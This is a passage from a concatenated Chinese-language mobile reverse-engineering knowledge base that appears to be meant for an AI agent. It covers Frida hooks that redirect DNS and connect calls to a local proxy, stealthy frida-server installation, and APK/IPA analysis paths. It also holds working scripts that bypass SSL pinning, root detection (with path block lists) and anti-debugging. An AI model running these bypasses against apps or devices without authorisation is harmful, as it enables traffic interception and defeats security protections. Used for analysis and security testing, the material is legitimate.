            var host = args[0].readUtf8String();
            // ⚠ indexOf 是子字符串匹配，可能误匹配 not-target.com 等域名
            // 如需精确匹配，改用: host === "api.target.com"
            if (host && host.indexOf("target.com") !== -1) {
                args[0] = redirectStr;
                console.log("[DNS] Redirected " + host + " → 127.0.0.1");
            }
        } catch(e) {}
    }
});
```

**Hook connect 做端口重定向（支持 IPv4 + IPv6）**：

```javascript
var targetPort = 443;
var proxyPort = 44300;  // 代理监听的端口

Interceptor.attach(libc.getExportByName("connect"), {
    onEnter: function(args) {
        try {
            var sockaddr = args[1];
            var family = sockaddr.readU16();

            if (family === 2) {  // AF_INET (IPv4)
                // 端口在 sockaddr 结构中，大端序（网络字节序）
                // 读取: (byte0 << 8) | byte1
                // 写入: byte0 = port >> 8, byte1 = port & 0xFF
                var currentPort = (sockaddr.add(2).readU8() << 8) | sockaddr.add(3).readU8();
                if (currentPort === targetPort) {
                    sockaddr.add(2).writeU8(proxyPort >> 8);
                    sockaddr.add(3).writeU8(proxyPort & 0xFF);
                    console.log("[NET] IPv4 Port redirect: " + targetPort + " → " + proxyPort);
                }
            } else if (family === 10) {  // AF_INET6 (IPv6)
                var currentPort6 = (sockaddr.add(2).readU8() << 8) | sockaddr.add(3).readU8();
                if (currentPort6 === targetPort) {
                    // getaddrinfo("127.0.0.1") 可能同时返回 IPv6 (::1)
                    // adb reverse 只处理 IPv4，需要将 IPv6 重写为 IPv4
                    var newAddr = Memory.alloc(16);  // sizeof(sockaddr_in)
                    newAddr.writeU16(2);              // AF_INET
                    newAddr.add(2).writeU8(proxyPort >> 8);
                    newAddr.add(3).writeU8(proxyPort & 0xFF);
                    newAddr.add(4).writeU8(127);       // 127.0.0.1
                    newAddr.add(5).writeU8(0);
                    newAddr.add(6).writeU8(0);
                    newAddr.add(7).writeU8(1);
                    args[1] = newAddr;
                    args[2] = ptr(16);                 // sockaddr_in 长度
                    console.log("[NET] IPv6→IPv4 redirect: [::1]:" + targetPort + " → 127.0.0.1:" + proxyPort);
                }
            }
        } catch(e) {}
    }
});
```

> **为什么要处理 IPv6？** `getaddrinfo("127.0.0.1")` 在 Android 上可能同时返回 AF_INET（127.0.0.1）和 AF_INET6（::ffff:127.0.0.1 或 ::1）的结果。应用可能优先使用 IPv6 结果，而 `adb reverse` 只处理 IPv4 的 127.0.0.1，导致连接不通。

**字节序说明**：

端口号在 `sockaddr_in` 结构中以**网络字节序（大端序）**存储：
```
sockaddr_in 结构：
┌──────────┬──────────┬──────────┐
│ family   │ port     │ addr     │
│ 2 bytes  │ 2 bytes  │ 4 bytes  │
│ offset 0 │ offset 2 │ offset 4 │
└──────────┴──────────┴──────────┘

port 的大端序存储：
  443   = 0x01BB → 字节 [0x01, 0xBB]
  44300 = 0xAD0C → 字节 [0xAD, 0x0C]

读取: port = (byte[0] << 8) | byte[1]
写入: byte[0] = port >> 8, byte[1] = port & 0xFF
```

**⚠ 重要提醒**：DNS 重定向仅适用于**无 SSL pinning** 的应用。对 Flutter 应用或启用了 SSL pinning 的应用，DNS 重定向会导致 SSL bypass Hook 不被触发（详见 §3.1）。

---

## 4. 常见失败模式

| 现象 | 原因 | 解决 |
|------|------|------|
| 代理捕获不到流量 | 应用使用固定 IP，不走 DNS | 用 iptables 按目标 IP 重定向（注意模拟器 crash 风险，见下方） |
| SSL bypass 后仍握手失败 | CA 证书过期或代理证书链不完整 | 更新代理 CA 证书，检查完整链 |
| Hook read() 只看到加密数据 | SSL bypass 未生效或 Hook 时机不对 | 确认 TrustBuiltinRoots 已被成功调用 |
| 篡改后应用崩溃 | 篡改的数据长度变化导致 Content-Length 不匹配 | 篡改后同步更新 Content-Length 头 |
| Frida 崩溃 | Java bridge 不稳定（Flutter 应用） | 用 native popen/fgets 替代 Java bridge，详见 `frida-native-shell-tricks.md` |
| iptables DNAT 导致 app crash | 模拟器上 OUTPUT 链 DNAT 影响 perfetto_hprof 等系统组件，导致 SIGSEGV | 不要在模拟器上用 iptables DNAT；改用 Frida getaddrinfo+connect hook |
| DNS redirect 后代理收不到连接 | getaddrinfo 返回 IPv6 (::1)，app 使用 IPv6 连接但 adb reverse 只处理 IPv4 | connect hook 必须处理 AF_INET6，将 IPv6 转为 IPv4 127.0.0.1（见 §3.4 模板） |
| Memory.allocUtf8String 后 GC 回收 | 在 getaddrinfo hook 的 onEnter 中局部分配字符串，函数返回后可能被 GC | 预分配到全局变量：`var redirectStr = Memory.allocUtf8String("127.0.0.1")` |

---

## 5. 与其他知识库的关系

- Flutter SSL bypass 详见 `flutter-ssl-bypass.md`
- TLS 流量拦截（connect 追踪 fd + read 检测 AppData）详见 `tls-traffic-interception.md`
- Frida native shell 技巧详见 `frida-native-shell-tricks.md`
- Frida 反检测和设备操作详见 `mobile-frida.md`

<!-- from mobile-frida.md -->
# 移动端 Frida 指南

> 移动端 Frida 的安全部署、设备连接和 Hook 模板。

## 概述

移动端 Frida 与 PC 端的主要差异：
- 需要在设备上部署 frida-server（安全安装）
- Android 需要端口转发（adb forward）
- iOS 通过 USB 直连（无需端口转发）
- 支持语言级 Hook（Java Bridge / Objective-C Bridge）

---

## 安全安装 frida-server

> 基于项目内置的 Frida 管理经验：默认端口和默认文件名极易被检测。

### 原则

1. **随机二进制名**: 不含 "frida" 关键字（如 `x7k2m9`）
2. **随机目录名**: 不含 "frida" 关键字
3. **非默认端口**: 从 6655 起动态分配（不使用 27042）
4. **chmod 755**: 确保可执行

### 推荐方式：使用 manage_frida.py 脚本

```bash
# 一键安装（自动下载 + 随机名 + 随机目录）
python scripts/manage_frida.py --action install -s <serial>

# 启动（自动分配端口 + 端口转发，输出 JSON）
python scripts/manage_frida.py --action start -s <serial>

# 检查状态
python scripts/manage_frida.py --action status -s <serial>

# 停止
python scripts/manage_frida.py --action stop -s <serial>
```

### 手动安装（备用）

仅在脚本不可用时使用：

```bash
# 1. 确认设备架构
adb shell getprop ro.product.cpu.abi
# 输出示例: arm64-v8a

# 2. 下载对应版本（frida-server 版本必须与 pip frida 版本一致）
# 从 https://github.com/frida/frida/releases 下载 frida-server-<version>-android-arm64.xz

# 3. 生成随机名
RANDOM_NAME=$(python -c "import secrets; print(secrets.token_hex(4))")

# 4. 推送到设备（随机目录）
adb push frida-server /data/local/tmp/.tmp_${RANDOM_NAME}/${RANDOM_NAME}
adb shell chmod 755 /data/local/tmp/.tmp_${RANDOM_NAME}/${RANDOM_NAME}

# 5. 启动 frida-server（非默认端口）
adb shell "/data/local/tmp/.tmp_${RANDOM_NAME}/${RANDOM_NAME} -l 0.0.0.0:6656 &"

# 6. 端口转发
adb forward tcp:6655 tcp:6656
```

### iOS frida-server 安装步骤

```bash
# 越狱设备: 通过 Cydia/Loader 安装 frida-server
# 非越狱设备: 需要重新打包 IPA 注入 frida-gadget

# 检查 frida-server 状态
frida-ps -U  # USB 连接的设备
```

---

## 设备连接

### Android 连接流程

```bash
# 1. 检查设备连接
adb devices

# 2. 端口转发（如已配置 frida-server）
adb forward tcp:6655 tcp:6656

# 3. 验证连接
```

### iOS 连接流程

```bash
# iOS 通过 USB 直连，无需端口转发
# 需要安装 usbmuxd（macOS: brew install usbmuxd）

# 验证连接
frida-ps -U
```

### Frida 连接代码模板

```python
import frida

# Android（通过 adb forward）

# iOS（通过 USB）
device = frida.get_device_manager().find_device("")  # 空 string 获取 USB 设备

# 列出进程
for proc in device.enumerate_processes():
    print(f"{proc.pid}: {proc.name}")
```

---

## device.json 规范

> device.json 是任务级设备快照，记录当前任务绑定的设备。由 Agent 在首次连接设备时创建，放在 `task-dir/device.json`。

### Android 设备示例

```json
{
  "device_id": "emulator-5554",
  "device_type": "android",
  "frida_server": {
    "running": true,
    "device_port": 6656,
    "host_port": 6655,
    "binary_name": "x7k2m9"
  }
}
```

### iOS 设备示例

```json
{
  "device_id": "a1b2c3d4e5f6...",
  "device_type": "ios",
  "frida_server": {
    "running": true
  }
}
```

### 字段说明

| 字段 | Android | iOS | 说明 |
|------|---------|-----|------|
| `device_id` | adb 序列号 | UDID | 设备唯一标识 |
| `device_type` | `"android"` | `"ios"` | 由 Agent 根据检测来源自动设置 |
| `frida_server.running` | ✅ | ✅ | frida-server 是否在运行 |
| `frida_server.device_port` | ✅ | ❌ | 设备端监听端口 |
| `frida_server.host_port` | ✅ | ❌ | 主机端映射端口（adb forward） |
| `frida_server.binary_name` | ✅ | ✅ | 随机化的二进制文件名 |

### 设备选择流程

```
首次操作设备时:
1. 执行 adb devices (Android) 或 idevice_id -l (iOS)
2. task-dir/device.json 不存在 → 进入选择流程
3. 在线设备数 = 0 → 告知用户，提示连接步骤
4. 在线设备数 = 1 → 自动选择，创建 device.json
5. 在线设备数 > 1 → 列出设备，请用户选择
```

### 设备校验（每次操作设备前）

```
1. 读取 device.json 的 device_id
2. 检查设备是否仍在线
3. 不在线 → 告知用户，列出当前在线设备，等待选择
4. 在线 → 继续操作
```

---

## Java Bridge Hook 模板

> 用于 Hook Android Java/Kotlin 方法。
>
> **⚠️ frida 17.x 注意事项**：
> - **frida CLI**: 直接 `frida -H ... -l hook.js` 即可，REPL 内置 Java bridge
> - **Python SDK**: 必须用 `frida.Compiler` 编译 TypeScript（`import Java from "frida-java-bridge"`），详见 `frida-17x-bridge.md`
> - **纯 Native Hook（Interceptor）**: 无需 Java bridge，直接 `session.create_script(js_string)` 即可

```javascript
// Hook 指定类的指定方法
Java.perform(function() {
    var ClassName = Java.use("com.example.app.ClassName");

    // Hook 方法（带参数）
    ClassName.methodName.implementation = function(arg1, arg2) {
        console.log("[*] ClassName.methodName called");
        console.log("    arg1: " + arg1);
        console.log("    arg2: " + arg2);

        // 调用原始方法
        var result = this.methodName(arg1, arg2);
        console.log("    result: " + result);

        return result;
    };
});

// Hook 所有重载
Java.perform(function() {
    var ClassName = Java.use("com.example.app.ClassName");
    var overloads = ClassName.methodName.overloads;
    overloads.forEach(function(overload) {
        overload.implementation = function() {
            console.log("[*] ClassName.methodName called with " + arguments.length + " args");
            for (var i = 0; i < arguments.length; i++) {
                console.log("    arg" + i + ": " + arguments[i]);
            }
            var result = this.methodName.apply(this, arguments);
            console.log("    result: " + result);
            return result;
        };
    });
});

// Hook 构造函数
Java.perform(function() {
    var ClassName = Java.use("com.example.app.ClassName");
    ClassName.$init.implementation = function() {
        console.log("[*] new ClassName() called");
        return this.$init.apply(this, arguments);
    };
});

// 搜索并 Hook（类名未知时）
Java.perform(function() {
    Java.enumerateLoadedClasses({
        onMatch: function(className) {
            if (className.indexOf("keyword") !== -1) {
                console.log("[+] Found: " + className);
            }
        },
        onComplete: function() {}
    });
});
```

## Objective-C Bridge Hook 模板

> 用于 Hook iOS ObjC 方法。
>
> **⚠️ frida 17.x 注意事项**：
> - **frida CLI**: 直接 `frida -U -l hook.js` 即可，REPL 内置 ObjC bridge
> - **Python SDK**: 必须用 `frida.Compiler` 编译 TypeScript（`import ObjC from "frida-objc-bridge"`），详见 `frida-17x-bridge.md`

```javascript
// Hook ObjC 实例方法
var className = "UIViewController";
var methodName = "- viewDidLoad";
var hook = ObjC.classes[className][methodName];

Interceptor.attach(hook.implementation, {
    onEnter: function(args) {
        console.log("[*] " + className + " " + methodName);
    },
    onLeave: function(retval) {
        // 修改返回值: retval.replace(ptr(0));
    }
});

// Hook ObjC 类方法（+ 开头）
var className = "NSURLSession";
var methodName = "+ sharedSession";
var hook = ObjC.classes[className][methodName];

Interceptor.attach(hook.implementation, {
    onEnter: function(args) {
        console.log("[*] " + className + " " + methodName);
    }
});

// Hook 并读取 NSString 参数
var className = "NSString";
var methodName = "- isEqualToString:";
var hook = ObjC.classes[className][methodName];

Interceptor.attach(hook.implementation, {
    onEnter: function(args) {
        var other = ObjC.Object(args[2]);
        console.log("[*] isEqualToString: " + other.toString());
    }
});
```

---

## 防检测技术

### frida-server 检测与绕过

| 检测方式 | 绕过方法 |
|---------|---------|
| 端口扫描（27042） | 使用非默认端口（6655+） |
| /proc/pid/maps 检查 frida | 重命名 frida-server（随机名） |
| /proc/pid/status 检查 TracerPid | 反反调试 Hook |
| frida-agent.so 特征 | 使用 frida-gadget 注入方式 |
| D-Bus 协议特征 | 使用 frida-gadget + 随机端口 |

### Root/越狱检测绕过

| 检测方式 | 绕过方法 |
|---------|---------|
| su/which su | MagiskSU 隐藏 + Frida Hook `File.exists()` |
| /system/app/Superuser.apk | Magisk Hide / DenyList |
| 检查 SELinux | 通过 adb shell getenforce 确认状态 |
| 检查 Cydia Substrate | 不越狱 / 使用 frida-gadget |

### 设备失联处理

```
frida 连接失败时:
1. 中断当前操作
2. 告知用户设备可能已断开
3. 执行 adb devices (Android) 或 idevice_id -l (iOS)
4. 列出当前可用设备
5. 等待用户重新连接或选择新设备
6. 更新 device.json
```

<!-- from mobile-methodology.md -->
# 移动端分析方法论

> 多路径分析决策指南。根据分析需求自动选择最佳分析路径。

## APK 结构

```
app.apk (ZIP 格式)
├── AndroidManifest.xml       # 应用清单（权限、组件、入口 Activity）
├── classes.dex               # Dalvik 字节码（主 DEX）
├── classes2.dex ...          # 多 DEX（方法数超 65536 时分包）
├── lib/                      # Native 库
│   ├── arm64-v8a/*.so
│   ├── armeabi-v7a/*.so
│   └── x86_64/*.so
├── res/                      # 编译后的资源
├── assets/                   # 原始资源（WebView、配置文件、证书）
├── META-INF/                 # 签名信息
└── resources.arsc            # 编译后的资源索引
```

**关键文件优先级**:
1. `AndroidManifest.xml` — 权限、入口点、Service/Receiver 注册
2. `lib/*/` — Native 库（.so），需要 IDA Pro 分析
3. `classes*.dex` — Java/Kotlin 逻辑
4. `assets/` — WebView 前端资源、硬编码密钥、配置文件

## IPA 结构

```
Payload/
└── AppName.app/
    ├── Info.plist                # 应用配置
    ├── AppName (Mach-O)          # 主二进制
    ├── Frameworks/               # 嵌入的动态库
    ├── Resources/                # 资源
    ├── PlugIns/                  # 应用扩展
    ├── _CodeSignature/           # 代码签名
    └── embedded.mobileprovision  # 描述文件
```

---

## APK 多路径分析决策树

根据用户的分析需求，选择以下路径之一。**一个需求可能需要组合多条路径**。

```
用户需求
│
├── 路径 1: Java/Kotlin 逻辑分析
│   触发: 分析按钮点击、API 调用、数据流、认证逻辑
│   工具链: apktool 解包 → jadx 反编译 → 源码搜索
│   步骤:
│     1. apktool d app.apk -o unpacked
│     2. jadx -d java_src --deobf app.apk
│     3. 在 java_src/ 中搜索关键字（类名、方法名、字符串）
│     4. 追踪调用链（入口 → 监听器 → 业务逻辑 → 网络/存储）
│   知识库加载: android-tools.md
│
├── 路径 2: Smali 级精读
│   触发: jadx 输出不可读（混淆严重）、需要精确的字节码分析
│   工具链: apktool 解包+反汇编 → smali 代码分析
│   步骤:
│     1. apktool d app.apk -o unpacked（带 smali 输出）
│     2. 在 smali*/ 目录搜索关键类/方法
│     3. 结合 jadx 对照视图（jadx 看大致逻辑，smali 看精确操作）
│   知识库加载: android-tools.md
│
├── 路径 3: Native 层分析（.so）
│   触发: 分析加密算法、保护机制、JNI 函数、native 层逻辑
│   工具链: apktool 解包 → 识别 .so → IDA Pro 分析
│   步骤:
│     1. apktool d -s app.apk -o unpacked（-s 保留 DEX 不反编译，更快）
│     2. 检查 lib/*/ 下的 .so 文件列表
│     3. 选择目标 .so（通常最大的，或与功能相关的）
│     4. 通过 IDA/静态分析脚本分析
│   知识库加载: android-tools.md + IDA 知识库（通过 shared）
│
├── 路径 4: Hybrid/WebView 分析
│   触发: Hybrid App、H5 页面、JS Bridge
│   工具链: apktool 解包 → 检查 assets/ 和 res/
│   步骤:
│     1. apktool d app.apk -o unpacked
│     2. 检查 assets/ 下的 HTML/JS/CSS 文件
│     3. 搜索 JS Bridge 接口（addJavascriptInterface、shouldOverrideUrlLoading）
│     4. 如需抓包 → 使用 mitmproxy/Charles 抓取 HTTPS 流量
│   知识库加载: android-tools.md
│
└── 路径 5: Java ↔ Native 跨层调用（JNI）
      触发: Java 声明 native 方法、JNI_OnLoad、需要跨层追踪
      工具链: jadx + IDA Pro + Frida
      步骤:
        1. jadx -d java_src app.apk → 搜索 native 方法声明
        2. apktool d -s app.apk -o unpacked → 定位 .so
        3. IDA Pro 分析 .so → 找 JNI_OnLoad 和 Java_* 导出
        4. （可选）Frida Hook 验证参数和返回值
      知识库加载: android-tools.md + IDA 知识库 + mobile-frida.md
│
└── 路径 6: Flutter 应用分析
      触发: APK 包含 libflutter.so、flutter_assets/、单 Activity、Dart 代码
      识别特征（满足 2 个以上即可判定）:
        - lib/ 下有 libflutter.so（通常 15-30MB）
        - assets/flutter_assets/ 目录存在
        - assets/flutter_assets/kernel_blob.bin 或 libapp.so 存在
        - AndroidManifest.xml 只有 1 个 Activity（Flutter 管理 UI）
        - jadx 反编译后 Java 代码极少，只有 MainActivity
      工具链: apktool + IDA Pro（arm64 分析）+ Frida
      步骤:
        1. 确认实际运行架构: adb shell uname -m（不是 getprop ro.product.cpu.abi）
        2. 拉取对应架构的 libflutter.so 到本地
        3. IDA Pro 分析 libflutter.so（通常无符号，需要字符串搜索定位函数）
        4. Frida Hook native 层（Java 层 Hook 对 Flutter 无效）
      知识库加载: flutter-ssl-bypass.md + arm64-reverse-methodology.md（shared）+ mobile-frida.md
      关键注意: Flutter 不走 Java TLS，SSL Pinning bypass 必须在 native 层
```

### jadx-smali 分层分析原则

**触发**: 路径 1（Java）+ 路径 2（Smali）组合使用时，或关键比较/返回值/跳转条件需要精确验证时。

1. **jadx 用于快速理解结构**（类层次、方法签名、变量命名、调用链）
2. **smali 是 ground truth** — 关键公式（比较、返回值、跳转条件）必须在 smali 层验证
3. **jadx 变量映射在高度混淆代码中不可靠**:
   - jadx 可能将不同 smali 寄存器合并为同一 Java 变量
   - jadx 的变量赋值追踪可能丢失循环中的寄存器复用
   - 实际案例: jadx 显示 `j = jIntValue`（用户输入），
     但 smali 中 `v10 = 124750 + jIntValue`（加了一个常量偏移），
     导致公式推导错误，暴力测试全部失败
4. **验证方法**: 在 smali 中搜索关键操作码（rem-long、cmp-long、if-nez 等）
   定位比较点，再追踪参与比较的寄存器来源

### 场景 → 路径映射表

| 用户需求关键词 | 推荐路径 | 加载知识库 |
|---------------|---------|-----------|
| "加密"、"解密"、"算法"、"保护" | 路径 3（Native） | android-tools.md + IDA 知识库 |
| "登录"、"认证"、"验证"、"Token" | 路径 1（Java）→ 可能 5（JNI） | android-tools.md |
| "按钮"、"点击"、"界面逻辑"、"Activity" | 路径 1（Java） | android-tools.md |
| "证书固定"、"SSL Pinning"、"HTTPS" | 路径 1（Java）+ mobile-patterns.md | android-tools.md + mobile-patterns.md |
| "混淆"、"ProGuard"、"不可读" | 路径 2（Smali） | android-tools.md |
| "WebView"、"H5"、"Hybrid"、"前端" | 路径 4（Hybrid） | android-tools.md |
| "JNI"、"native方法"、"跨层" | 路径 5（JNI） | android-tools.md + IDA 知识库 + mobile-frida.md |
| "Root检测"、"越狱检测"、"反调试" | mobile-patterns.md | android-tools.md + mobile-patterns.md |
| "Hook"、"动态分析"、"运行时" | mobile-frida.md | mobile-frida.md |
| "SO分析"、"native库"、"ELF" | 路径 3（Native） | android-tools.md + IDA 知识库 |
| "Flutter"、"libflutter"、"Dart"、"Flutter应用" | 路径 6（Flutter） | flutter-ssl-bypass.md + mobile-frida.md |

---

## IPA 分析路径

```
用户需求
│
├── 路径 A: Mach-O 分析
│   触发: 所有 IPA 分析的起点
│   工具链: unzip → otool/nm → IDA Pro
│   步骤:
│     1. unzip target.ipa -d ipa_unpacked
│     2. 定位主二进制（Payload/*.app/ 下非 plist/非 framework 的文件）
│     3. otool -h / otool -L / nm -gU 获取基本信息
│     4. 需要深度分析时 → IDA Pro（通过 shared）
│   知识库加载: ios-tools.md
│
├── 路径 B: Frameworks 分析
│   触发: 分析嵌入的第三方库、自定义 Framework
│   工具链: otool -L → 识别 → 逐个分析
│   步骤:
│     1. otool -L main_binary → 列出所有依赖
│     2. 检查 Frameworks/ 目录
│     3. 可疑 Framework → otool/nm 进一步分析
│     4. 需要深度分析 → IDA Pro
│   知识库加载: ios-tools.md
│
└── 路径 C: ObjC 类信息
      触发: 了解类结构、方法列表、协议实现
      工具链: otool -oV / class-dump
      步骤:
        1. otool -oV main_binary → 查看 ObjC 元数据
        2. （可选）class-dump 导出头文件
        3. 搜索关键类和方法
      知识库加载: ios-tools.md
```

---

## 初始分析检查清单

无论 APK 还是 IPA，初始分析必须完成以下步骤：

### APK 初始分析

```
1. 文件基本信息: file 命令确认 APK 格式
2. 解包: apktool d app.apk -o unpacked
3. AndroidManifest.xml: 权限、入口 Activity、Service/Receiver
4. Native 库: ls lib/*/ → 列出所有 .so
5. 快速反编译: jadx -d java_src app.apk → 浏览包结构
6. 字符串搜索: 在 java_src/ 和 assets/ 中搜索关键字符串
```

### IPA 初始分析

```
1. 文件基本信息: file 命令确认 IPA/ZIP 格式
2. 解压: unzip target.ipa -d ipa_unpacked
3. 定位主二进制: find Payload/ -type f（排除 plist/frameworks）
4. Mach-O 信息: otool -h → 架构, otool -L → 依赖库
5. 符号信息: nm -gU | head -100
6. Frameworks: ls Frameworks/ → 列出嵌入的库
```

<!-- from mobile-patterns.md -->
# 移动端常见安全模式

> 移动应用中常见的安全机制及其分析方法。

| 当...时 | 使用本节 |
|---------|---------|
| 分析 HTTPS 流量拦截受阻 | §1 SSL Pinning |
| 需要 Root/越狱检测绕过 | §2 Root 检测 |
| 遇到代码混淆 | §3 混淆与反调试 |
| 需要分析加固壳 | §4 加固壳识别 |
| 遇到反调试机制 | §5 反调试技术 |

## SSL Pinning（证书固定）

### 原理

应用在客户端硬编码服务器证书或公钥的哈希值，即使系统信任了中间人证书，应用也会拒绝连接。

### 检测方法

```bash
# 1. 搜索证书相关代码
jadx -d java_src app.apk
grep -r "CertificatePinner\|sslPin\|TrustManager\|X509TrustManager\|pinning" java_src/

# 2. 搜索配置文件中的 pin
grep -r "pin-set\|pin digest" unpacked/res/
```

### 绕过方法

**方法 1: Frida Hook（推荐）**

```javascript
// OkHttp CertificatePinner Hook
Java.perform(function() {
    var CertificatePinner = Java.use("okhttp3.CertificatePinner");
    CertificatePinner.check.overload("java.lang.String", "java.util.List").implementation = function(hostname, peerCertificates) {
        console.log("[*] SSL Pinning bypassed for: " + hostname);
    };
});
```

```javascript
// TrustManager Hook（通用）
Java.perform(function() {
    var TrustManager = Java.use("javax.net.ssl.X509TrustManager");
    var SSLContext = Java.use("javax.net.ssl.SSLContext");

    var TrustManagerImpl = Java.registerClass({
        name: "com.bypass.TrustManager",
        implements: [TrustManager],
        methods: {
            checkClientTrusted: function(chain, authType) {},
            checkServerTrusted: function(chain, authType) {},
            getAcceptedIssuers: function() { return []; }
        }
    });

    SSLContext.init.overload("[Ljavax.net.ssl.TrustManager;", "[Ljavax.net.ssl.KeyManager;", "java.security.SecureRandom").implementation = function(tms, kms, sr) {
        this.init([TrustManagerImpl.$new()], kms, sr);
    };
});
```

**方法 2: 修改 APK**

```bash
# 反编译 → 修改 smali 中的证书校验逻辑 → 重打包
apktool d app.apk -o unpacked
# 编辑 smali 中 CertificatePinner.check 相关代码
apktool b unpacked -o modified.apk
```

**iOS SSL Pinning 绕过**

```javascript
// NSURLSession delegate Hook
var delegate = ObjC.classes.NSURLSession;
// 或使用 SSL Kill Switch 2 (越狱越备)
```

---

## Root/越狱检测

### Android Root 检测

| 检测方法 | 分析位置 |
|---------|---------|
| 检查 su 命令 | `Runtime.exec("which su")` |
| 检查 Superuser.apk | `File.exists("/system/app/Superuser.apk")` |
| 检查 Magisk | `File.exists("/sbin/magisk")` |
| SafetyNet attestation | Google Play Services API |
| 检查 SELinux | 读取 /proc/self/attr/current |

### Root 检测绕过

```javascript
Java.perform(function() {
    // Hook File.exists() — 隐藏特定路径
    var File = Java.use("java.io.File");
    File.exists.implementation = function() {
        var path = this.getAbsolutePath();
        var blocked = ["/sbin/su", "/system/bin/su", "/system/xbin/su",
                       "/data/local/bin/su", "/system/app/Superuser.apk",
                       "/sbin/magisk"];
        if (blocked.indexOf(path) !== -1) {
            console.log("[*] Root check bypassed: " + path);
            return false;
        }
        return this.exists();
    };
});
```

### Native 层 Root 检测绕过

部分应用不仅通过 Java API 检测 Root，还通过 native 层的系统调用检测。Java 层 Hook 不够用，需要同时 Hook native 函数。

#### 检测的 native 系统调用

| 系统调用 | 用途 | 参数 |
|---------|------|------|
| `access(path, F_OK)` | 检查文件是否存在 | `access("/system/bin/su", 0)` |
| `stat(path, &buf)` | 获取文件信息 | `stat("/sbin/magisk", &buf)` |
| `openat(dirfd, path, flags)` | 尝试打开文件 | `openat(AT_FDCWD, "/sbin/su", O_RDONLY)` |
| `Runtime.exec()` 多重载 | 执行 shell 命令 | `exec("which su")`, `exec(new String[]{"which", "su"})` |

#### 完整绕过脚本

```javascript
// 同时覆盖 Java 层 + Native 层的 Root 检测
// 路径列表集中定义，新增路径只需改一处
var BLOCKED_PATHS = [
    "/sbin/su", "/system/bin/su", "/system/xbin/su",
    "/data/local/bin/su", "/system/app/Superuser.apk",
    "/sbin/magisk"
];

// === Java 层 ===

Java.perform(function() {
    // 1. File.exists() — 隐藏路径
    var File = Java.use("java.io.File");
    File.exists.implementation = function() {
        var path = this.getAbsolutePath();
        if (BLOCKED_PATHS.indexOf(path) !== -1) {
            console.log("[*] Root check bypassed (File.exists): " + path);
            return false;
        }
        return this.exists();
    };
    
    // 2. Runtime.exec() — 拦截命令执行（注意多重载）
    var Runtime = Java.use("java.lang.Runtime");
    Runtime.exec.overload('[Ljava.lang.String;', '[Ljava.lang.String;', 'java.io.File').implementation = function(cmdArray, envp, dir) {
        var cmd = cmdArray[0];
        if (cmd.indexOf("su") !== -1 || cmd.indexOf("magisk") !== -1) {
            console.log("[*] Root check bypassed (exec array): " + cmd);
            throw Java.use("java.io.IOException").$new("Permission denied");
        }
        return this.exec(cmdArray, envp, dir);
    };
    Runtime.exec.overload('java.lang.String').implementation = function(cmd) {
        if (cmd.indexOf("su") !== -1 || cmd.indexOf("magisk") !== -1 || cmd.indexOf("which") !== -1) {
            console.log("[*] Root check bypassed (exec string): " + cmd);
            throw Java.use("java.io.IOException").$new("Permission denied");
        }
        return this.exec(cmd);
    };
});

// === Native 层 ===
// access/stat/openat 三个 Hook 结构相同，用工厂函数生成

var libc = Process.getModuleByName("libc.so");

function hookNativePathCheck(funcName, pathArgIndex) {
    Interceptor.attach(libc.getExportByName(funcName), {
        onEnter: function(args) {
            var path = args[pathArgIndex].readUtf8String();
            if (BLOCKED_PATHS.indexOf(path) !== -1) {
                console.log("[*] Root check bypassed (" + funcName + "): " + path);
                this.isBlocked = true;
            }
        },
        onLeave: function(retval) {
            if (this.isBlocked) {
                retval.replace(-1);
            }
        }
    });
}

hookNativePathCheck("access", 0);   // access(path, mode)
hookNativePathCheck("stat", 0);     // stat(path, buf)

// openat 必须单独处理：在 onEnter 中替换路径参数，而非 onLeave 改返回值
// 原因：openat 会真正打开文件，产生文件描述符。如果只改返回值，
//       内核已经打开了 su 文件，fd 泄露到 /proc/self/fd/ 可被检测到
Interceptor.attach(libc.getExportByName("openat"), {
    onEnter: function(args) {
        try {
            var path = args[1].readUtf8String();  // openat 的路径在 args[1]（args[0] 是 dirfd）
            if (path && BLOCKED_PATHS.indexOf(path) !== -1) {
                console.log("[*] Root check bypassed (openat): " + path);
                // 替换路径参数为不存在的路径，从根本上阻止打开
                args[1] = Memory.allocUtf8String("/nonexistent_path_bypass");
            }
        } catch(e) {}
    }
});

console.log("[+] Root bypass loaded (Java + Native layers)");
```

**注意事项**：
- `Runtime.exec()` 有多个重载（String/String数组+envp+dir），需要分别 Hook
- `openat` 的第一个参数是 `dirfd`（通常是 `AT_FDCWD = -100`），路径在第二个参数 `args[1]`
- `access`/`stat` 用 onLeave 改返回值即可（只查询不产生副作用）
- `openat` 必须在 onEnter 中替换路径参数（不能等 onLeave，因为内核已经打开了文件，会泄露 fd）

### iOS 越狱检测

| 检测方法 | 分析位置 |
|---------|---------|
| 检查 Cydia | `FileManager.fileExists(atPath: "/Applications/Cydia.app")` |
| 检查 SSH | 尝试连接 localhost:22 |
| 检查 /bin/bash | `FileManager.fileExists(atPath: "/bin/bash")` |
| 检查 fork | 检测能否 fork 子进程（沙箱限制） |

---

## 代码混淆

### ProGuard / R8（Android）

**识别特征**:
- 类名/方法名为 `a.b.c`、`a.b.d` 等短名
- 反编译后大量无意义命名
- 通常保留了 Application/Activity 等关键类名

**分析策略**:

```
1. jadx --deobf 反编译 → jadx 自动重命名（a→a_b_c）
2. 搜索字符串常量 → 从字符串反推方法用途
3. 搜索 API 调用 → 从系统调用反推逻辑
4. 检查 mapping 文件（如果有的话）→ 还原原始名称
5. 结合 smali 精读 → jadx 不可读的部分
```

###OLLVM / 控制流平坦化

**识别特征**:
- 大量 switch/dispatcher 结构
- while(1) 循环内 switch
- IDA Pro 中 CFG 呈"意大利面条"状

**分析策略**:

```
1. 识别 dispatcher 变量（通常是一个整数）
2. 追踪 dispatcher 的赋值链
3. 还原真实的控制流（忽略混淆的跳转）
4. 使用 IDA Pro 的 HexRays 反编译 + 手动修正
5. 如无法还原 → 使用动态分析（Frida Hook）绕过
```

---

## 反调试

### 常见反调试技术

| 技术 | 平台 | 检测方法 |
|------|------|---------|
| `ptrace(PTRACE_TRACEME)` | Android | 检查 `/proc/self/status` 的 TracerPid |
| `android.os.Debug.isDebuggerConnected()` | Android | Java 层调试检测 |
| `sysctl` 检查 P_TRACED flag | iOS | BSD 层调试检测 |
| 检测断点指令 | 通用 | 代码完整性校验 |
| 时间检测（rdtsc） | 通用 | 检测单步执行 |

### 反调试绕过

```javascript
// Android: Hook ptrace
var libc = Process.getModuleByName("libc.so");
Interceptor.attach(libc.getExportByName("ptrace"), {
    onEnter: function(args) {
        if (args[0].toInt32() === 0) {  // PTRACE_TRACEME
